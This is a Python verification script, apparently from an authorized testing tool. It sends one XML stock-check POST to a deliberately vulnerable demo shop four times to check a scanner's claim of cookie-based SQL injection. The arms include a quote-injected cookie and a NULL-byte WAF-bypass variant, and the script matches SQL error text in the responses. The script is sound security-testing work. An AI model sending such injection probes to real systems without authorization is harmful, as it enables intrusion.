"""The one POST that decides the cookie-SQLi claim.

Burp's note points at POST /catalog/product/stock with the page's own XML body,
saying the session cookie is concatenated into a query and that a NULL byte gets
past the WAF. GET routes ignored the cookie entirely (round 17, 18 arms, zero
error), so the claim can only be settled on this POST.

Arms, same body each time:
  1 control   : no cookie at all
  2 clean     : the session cookie exactly as the server issued it
  3 quote     : the same cookie with one trailing quote
  4 null+quote: a NULL byte before the quote (the claimed WAF bypass)

Evidence is the difference against the control: status, body length, SQL error
text, or a 5xx. A server that answers all four identically says the cookie is
not in the query on this route either.
"""
from __future__ import annotations

import http.cookiejar
import json
import re
import sys
import time
import urllib.error
import urllib.request
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT))
from app import mutation  # noqa: E402

BASE = "https://ginandjuice.shop"
OUT = Path("labs/real-world/gj-r18")
UA = "Mozilla/5.0 (X11; Linux x86_64) Udjat/1.2 (authorized verifier)"
BODY = b"<stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>"
SQL_RX = re.compile(
    r"(SQLSTATE|SQL syntax|sqlite|mysql|postgres|ORA-\d|unterminated|syntax error)",
    re.I)


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None


def fetch_session_cookie() -> str:
    jar = http.cookiejar.CookieJar()
    op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar),
                                     NoRedirect())
    req = urllib.request.Request(BASE + "/catalog", headers={"User-Agent": UA})
    with op.open(req, timeout=25) as resp:
        resp.read(2000)
    for cookie in jar:
        if cookie.name == "session":
            return cookie.value
    return ""


def post(label: str, cookie_header: str | None) -> dict:
    reason = f"cookie-SQLi {label}: one XML stock check, cookie={'none' if cookie_header is None else label}"
    if not mutation.permit("POST", BASE + "/catalog/product/stock", BODY, reason):
        raise SystemExit("gate refused")
    headers = {"User-Agent": UA, "Content-Type": "application/xml",
               "Accept": "application/json"}
    if cookie_header is not None:
        headers["Cookie"] = cookie_header
    req = urllib.request.Request(BASE + "/catalog/product/stock", data=BODY,
                                 method="POST", headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=25) as resp:
            status, body = resp.status, resp.read(2000).decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        status, body = exc.code, exc.read(2000).decode("utf-8", "replace")
    finally:
        time.sleep(1.0)
    row = {"arm": label, "status": status, "len": len(body),
           "sql_error": bool(SQL_RX.search(body)),
           "body": " ".join(body.split())[:220]}
    print(f"{label:12s} {status} len={len(body):5d} sql_error={row['sql_error']}")
    print(f"  body: {row['body']!r}")
    return row


session = fetch_session_cookie()
print("session cookie obtained:", bool(session), "len", len(session))
rows = [post("control", None), post("clean", f"session={session}")]
if session:
    rows.append(post("quote", f"session={session}'"))
    rows.append(post("null+quote", f"session={session}%00'"))
baseline = rows[0]
report = {"session_present": bool(session), "rows": rows,
          "control": baseline}
diffs = [r for r in rows[1:]
         if r["status"] != baseline["status"] or abs(r["len"] - baseline["len"]) > 2
         or r["sql_error"]]
report["differing_arms"] = diffs
report["verdict"] = ("cookie reaches a query: an injected arm differs from the control"
                     if diffs else "no signal: every arm matches the control")
print("\nVERDICT:", report["verdict"])
(OUT / "cookie-sqli-post.json").write_text(json.dumps(report, indent=2), encoding="utf-8")
